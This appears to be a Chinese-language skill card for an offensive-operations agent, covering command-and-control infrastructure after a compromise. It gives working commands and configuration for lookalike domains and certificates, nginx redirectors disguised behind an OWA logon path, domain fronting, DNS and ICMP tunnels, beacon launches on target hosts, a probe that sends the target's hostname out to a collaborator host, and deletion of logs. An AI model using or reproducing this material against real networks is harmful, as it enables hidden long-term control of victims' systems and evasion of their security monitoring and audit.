---
name: c2-infrastructure
aliases: ["回连IP老被封怎么办", "要过CDN和流量审计", "得留一条备用通道", "大厂域名白名单怎么走"]
description: >-
  要长期控制、要被审计也不掉线时用。触发：需要过 CDN/WAF 与流量审计、需要备用通道、要藏掉真实回连 IP、
  目标环境只放行大厂域名（`*.microsoft.com` / `*.githubusercontent.com` / 对象存储 / SaaS API）、
  主通道静默、域名被封、证书临近到期。产出：一套可切换的通道基建（域名 + 证书 + 重定向器 + 双通道 + 重建命令 + 切换记录）。
group: postexp
chain_stage: ⑪ 拿权后·通道基建
absorbed:
  - C2-COVERT-CHANNELS §1 域名与证书 / §3 重定向器 / §5 域前置与 DoH / §9 失效重建
  - c2-infra / offensive-c2-frameworks 基础设施段 / opsec-hygiene 分离与日志边界
version: 1.0.0
---

# C2 基础设施（域名 / 证书 / 重定向器 / 隐蔽通道 / 失效重建）

## 一、触发信号

- 已控一台以上，但回连直连 VPS：`ss -tnp` 里对端是我方裸 IP，目的端口固定、间隔规律——流量设备一眼可摘。
- 目标侧出网白名单只放 `*.microsoft.com`、`*.windowsupdate.com`、`*.github.com`、对象存储与 SaaS API。
- 边缘面拦非浏览器 UA：`curl -A '' https://<DOMAIN>/` 回 403，带浏览器 UA 回 200。
- 主通道静默：超过两个 sleep 周期没有回包、`sessions` 一直空、握手报 `tls: bad certificate`；`dig` 已被黑洞、证书 30 天内到期、新证书数分钟内被 CT 监控扫到。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `channel-stable` | 通道连续 ≥30 分钟、每个 sleep 周期都有回包，且**双通道**里至少一条能切到另一条 | 三项齐：回连成功率 >90% + 心跳带抖动 + 备用通道实测可用 |
| `channel-up` | 单通道首次回连成功（收到一条 beacon 或一条命令回显） | 只证明链路通，未证明稳定 |
| `infra-ready` | 域名 / 证书 / 重定向器 / 监听都配好，目标侧未落地 | 有自检命令输出，无目标侧回连 |
| `false-positive` | 只在自有 VPS 上通（`entry_kind=self-only`）、或流量没出过我方这台机器 | 按未突破记，不进报告 |

硬门槛：`channel-stable` 必须给出**切换动作的实测记录**（停主通道 → 备用接手 → 再切回）。只写"我配了两条"最高记 `infra-ready`。

## 三、命令

### 3.1 域名与证书（先让"我们是谁"落在目标行业的语境里）

```bash
# 选型：与目标行业同源词、与官方相似不撞名（撞名会撞到真站）
for d in <CAND1> <CAND2> <CAND3>; do printf '%-24s ct:%s\n' "$d" "$(curl -s "https://crt.sh/?q=%25.$d&output=json" | jq 'length')"; done
# 签发：standalone 拿真证书，Let's Encrypt 的链在绝大多数终端里天然可信
sudo certbot certonly --standalone --agree-tos -m admin@<DOMAIN> -d <DOMAIN> -d cdn.<DOMAIN>
sudo install -m644 /etc/letsencrypt/live/<DOMAIN>/fullchain.pem /etc/nginx/ssl/<DOMAIN>.crt && sudo install -m600 /etc/letsencrypt/live/<DOMAIN>/privkey.pem /etc/nginx/ssl/<DOMAIN>.key
sudo certbot renew --dry-run            # 续期演练；真证书日期变化才是判据（见 §3.6）
echo '0 6 * * * root openssl x509 -checkend 604800 -noout -in /etc/nginx/ssl/<DOMAIN>.crt || systemctl start certbot-renew' | sudo tee /etc/cron.d/certwatch
# SNI 与证书匹配：给对要看到我们的 subject，给错要看到 fallback
openssl s_client -connect <VPS>:443 -servername <DOMAIN> </dev/null 2>/dev/null | openssl x509 -noout -subject -dates
openssl s_client -connect <VPS>:443 -servername wrong.<DOMAIN> </dev/null 2>/dev/null | grep -Ei 'subject=|alert'   # 期望看到 fallback 而非我们的证书
```

CDN 前置的两个约束：Cloudflare 开灰云（只做 DNS），否则目标侧看到的回连 IP 是 CF 段、我方被 100 MB 上传上限与限速卡住；国内 CDN 要备案主体，未备案域名回源直接被拦。

### 3.2 重定向器（把 teamserver 藏在后面，只认我们的流量）

拓扑（一级四层 → 二级七层 → teamserver 只听回环）：

```text
target ──HTTPS──> cdn.<DOMAIN> (CDN, 灰云) ──> r1.<DOMAIN> (VPS#1 / nginx stream / SNI 白名单)
                 └──> r2.<DOMAIN> (VPS#2 / nginx http / UA + 客户端证书) ──> teamserver 127.0.0.1:8443
```

```nginx
# 一级：四层只做 SNI 白名单（stream 块，不进 http）
stream {
  map $ssl_preread_server_name $upstream {
    default        127.0.0.1:9;          # 未命中即丢
    cdn.<DOMAIN>   127.0.0.1:9443;       # 转本地七层
  }
  server { listen 443; ssl_preread on; proxy_pass $upstream; proxy_timeout 600s; }
}
```

```nginx
# 二级：七层，只放行指定 UA 与路径，其余 302 到真站
server {
  listen 9443 ssl http2;
  server_name cdn.<DOMAIN>;  access_log off;
  ssl_certificate     /etc/nginx/ssl/<DOMAIN>.crt;  ssl_certificate_key /etc/nginx/ssl/<DOMAIN>.key;
  location = /owa/auth/logon.aspx {
    if ($http_user_agent !~* 'Mozilla/5\.0 .*Windows NT 10\.0') { return 302 https://www.microsoft.com/; }
    proxy_pass https://127.0.0.1:8443;
    proxy_set_header Host $host;
  }
  location / { return 302 https://www.microsoft.com/; }
}
```

```bash
# 只认客户端证书指纹（比 UA 难伪造）：两级都信同一张自签 CA；判据是无证书 302、有证书 200 且落到 teamserver
openssl req -x509 -newkey rsa:2048 -nodes -days 365 -keyout ca.key -out ca.crt -subj "/CN=<DOMAIN>"
curl -s --cert client.crt --key client.key https://cdn.<DOMAIN>/owa/auth/logon.aspx -o /dev/null -w '%{http_code}\n'
```

### 3.3 隐蔽通道选型（按目标实际放什么选，不按顺手选）

| 出网条件 | 通道 | 关键参数 | 判据 |
|---|---|---|---|
| 只放 443、要藏回连 IP | HTTPS + 域前置（真实 SNI = 高信誉域，`Host` = 自己的 CDN 租户） | `header "Host" "<TENANT>.cdn-provider.net"` | 目标侧握到 CDN 边缘，我方 IP 不出现在目标日志里 |
| 要绕本地 DNS 日志 / 只放 UDP 53 | DoH（`https://1.1.1.1/dns-query`）+ `iodine` / `dnscat2` | 自建权威 NS、`-M 1200`、`--doh-url` | `ip a` 出现 `dns0`；本地 DNS 日志里没有我们的查询 |
| 只放 ICMP | `ptunnel-ng` / `icmpsh` | 目标侧需 root/管理员 | ping 载荷里跑通一条 TCP |
| 只放 SaaS 白名单 | TG Bot `getUpdates` 长轮询 / Gist / S3 队列 | 文本 1–3 KB/s | 指令从队列里取到 |

```bash
# 域前置 + 真实 SNI：TLS 里是合法域，HTTP Host 是我们自己的 CDN 租户
curl -s --resolve cdn.<DOMAIN>:443:<CDN_IP> -H 'Host: <TENANT>.cdn-provider.net' https://cdn.<DOMAIN>/api/v2/ping -o /dev/null -w '%{http_code}\n'
# DoH 自检：解析走加密通道，本地 DNS 看不到我们查了什么
curl -s -H 'accept: application/dns-json' 'https://1.1.1.1/dns-query?name=cdn.<DOMAIN>&type=A' | jq -r '.Answer[].data'
# DNS 隧道：先让 ns1.<DOMAIN> 成为 t1.<DOMAIN> 的 NS，再起服务端
sudo iodined -f -c -P '<PASS>' 10.11.11.1 t1.<DOMAIN>
sudo iodine -f -P '<PASS>' -M 1200 t1.<DOMAIN>                     # 目标侧
ruby dnscat2-server.rb t1.<DOMAIN>                                 # 备选：抗限速更稳
./dnscat2 --dns server=t1.<DOMAIN>,port=53 --max-packets-per-second 20
sudo ptunnel-ng -x <PASS> -l 4455 -p <VPS>                         # ICMP 通道
```

### 3.4 落地与自检（先证明"能回"，再谈藏）

```bash
ss -lntp | grep -E ':(443|8443)\b'        # 监听只上这两个口：443 混在正常流量里，8443 在审计里像备用口
setcap 'cap_net_bind_service=+ep' /opt/beacon/<AGENT>              # 非 root 也能占 443
./<AGENT> --connect https://cdn.<DOMAIN> --sleep 300 --jitter 45 --retry-backoff 60,900   # 在 <TARGET> 上跑
./<AGENT> --connect https://cdn.<DOMAIN> --fallback-dns t1.<DOMAIN>   # 双通道互备：一条 HTTP 一条 DNS
# 通道自检三连，每次改动后按同一顺序跑
curl -s -o /dev/null -w 'l7:%{http_code}\n' https://cdn.<DOMAIN>/healthz; dig +short TXT ch.<DOMAIN> @1.1.1.1
tail -n 20 /var/log/nginx/minimal.log | awk '{print $1,$5,$7,$9}'
curl -s -o /dev/null -w 'egress:%{http_code}\n' http://<COLLAB>/e?h=$(hostname)   # 目标侧出网兜底探针：回连真到才算通
```

判据：`l7` 回 200/204、DNS 侧取到 TXT、access 日志里出现目标侧 IP 的请求行 —— 三条齐才叫通道起来；缺一条按"半通"记，别写进成果。

### 3.5 OPSEC（侦察机、落地机、回连机三台分开）

```bash
ssh -J jump@<VPS_RECON> -i ~/.ssh/<KEY> root@<VPS_TEAM>    # 侦察机跳板进 teamserver，三台互不可见
# nginx 只记必要字段：不记 UA、不记 Referer、不记我方内部路径
log_format minimal '$remote_addr - [$time_local] "$request_method $uri" $status $body_bytes_sent';  access_log /var/log/nginx/minimal.log minimal;
logrotate -f /etc/logrotate.d/nginxc2 && find /var/log/nginx -name '*.gz' -delete    # 日志只留 2 天，压缩包不留
if ($http_user_agent ~* '(curl|wget|python|nmap|nikto|zgrab)') { return 444; }      # 扫描器与调试工具直接 444
```

### 3.6 失效与重建（域名被封、证书过期、通道静默三条路）

```bash
# ① 域名被封：预置第二域名 + 第二 SNI，切换只改一条 DNS 记录
sed -i 's/cdn\.<DOMAIN>/cdn2.<DOMAIN>/' /etc/nginx/conf.d/c2.conf && nginx -t && systemctl reload nginx
./<AGENT> --connect https://cdn2.<DOMAIN> --sleep 300 --jitter 45    # 目标侧重落地后才生效
# ② 证书临期：提前 7 天强续，别等到握手失败
openssl x509 -checkend 604800 -noout -in /etc/nginx/ssl/<DOMAIN>.crt || sudo certbot renew --force-renewal
# ③ 通道静默自检顺序：本地监听 → 证书 → DNS → CDN 回源 → 最后才怀疑目标侧被杀
ss -lntp | grep 443; openssl s_client -connect <VPS>:443 -servername <DOMAIN> </dev/null 2>/dev/null | head -n 5
dig +short cdn.<DOMAIN>; curl -s -o /dev/null -w '%{http_code}\n' https://cdn.<DOMAIN>/healthz
tail -n 50 /var/log/nginx/minimal.log
```

判据：切换后新域名 15 分钟内收到第一条心跳才算完成；只改 DNS 而未重落地按"未生效"记。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 通道稳定（30 分钟 + 双通道可切） | 拿它把内网端口与网段拉出来 | `tunnel-c2`、`internal-pivot-scan` |
| 只放 DNS 的窄通道 | 只搬凭据与小样本 | `exfil` |
| 域前置 + 高信誉域可用 | 长期隐蔽回连、过白名单审计 | 本卡 §3.3 |
| 重定向器被终端信任 | 载荷投递复用同一套域名 | 本卡 §3.2、`ci-cd-supply-chain` |
| 通道被 WAF 掐 | 换 SNI / 换域名 / 换协议 | 本卡 §3.6 |
| 目标只放 SaaS | 用 SaaS 中继当控制面 | 本卡 §3.3 表最后一行 |

## 五、常见假阴性（这几条最容易判成"通道坏了"）

1. **CDN 拦非浏览器 UA**：`curl` 默认 UA 直接 403，植入体带 `Mozilla/5.0` 却正常回连；用 `curl -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'` 复测，否则把能用的通道判成死。
2. **SNI 与 Host 不一致被 RST**：域前置要求 TLS SNI 是**被信任的合法域**、HTTP `Host` 才是自己的 CDN 租户；两个都填自己的域名，中间设备直接 RST，症状是卡在握手。
3. **DNS 隧道被上游限速**：公共 DNS（8.8.8.8 / 1.1.1.1）对单域名 QPS 有阈值，`iodine` 按默认速率打过去就撞限速；`-M 1200` 降到 200–400 再测，或走自建权威 NS。
4. **心跳太规律被流量分析盯上**：固定 60 s、包长恒定的回连在 NetFlow 里一眼可摘；`--sleep 300 --jitter 45` 配合 `data_jitter`，把间隔与包长同时打散。
5. **`certbot renew --dry-run` 通过就当续期成功**：dry-run 走 staging 目录、不动真实证书；判据是 `openssl x509 -enddate` 的日期确实变了。同理，重定向器只测了浏览器就判"能用"也是假阳性——植入体的 UA、客户端证书、路径三者要同时命中，浏览器打开只说明 `location /` 那条 302 生效。

## 六、清理与留痕

- 顺序：先停目标侧客户端 → 再停重定向器 → 最后停 teamserver 并删 DNS 记录；反序会留半开连接与僵尸 beacon。
- 删域名、证书与配置：`certbot delete --cert-name <DOMAIN>`，撤 `<DOMAIN>` / `t1.<DOMAIN>` 的 A 与 NS 记录；
  `rm -f /etc/nginx/conf.d/c2.conf /etc/nginx/stream.d/c2.conf`，`nginx -t && systemctl reload nginx` 复核。
- 日志：`minimal.log` 与 `*.gz` 全清，`journalctl --vacuum-time=1d`；留痕只留自己撰写的 `<RUN>/03-c2-infra.md`。
- 留痕四项（报告只认这四项）：域名与证书指纹、重定向器三段地址（一级/二级/teamserver）、双通道实测切换记录、一行式重建命令。

## 七、与相邻卡的分工

本卡只管"通道怎么建、怎么藏、怎么换"：域名、证书、重定向器、隐蔽协议、OPSEC 分离、失效重建。**把内网拉出来**那一步（socks 起来、打内网端口、扫段、`entry_kind` 判定与留痕）全部交 `postexp/tunnel-c2` —— 那张卡管"用哪条通道把内网拉出来"，本卡管"这条通道本身长什么样、被掐了怎么换、换完怎么证明"。内网铺面交 `internal-pivot-scan`，数据搬出交 `exfil`，收工清场对齐 `opsec-hygiene` 与 `cleanup-verify`。
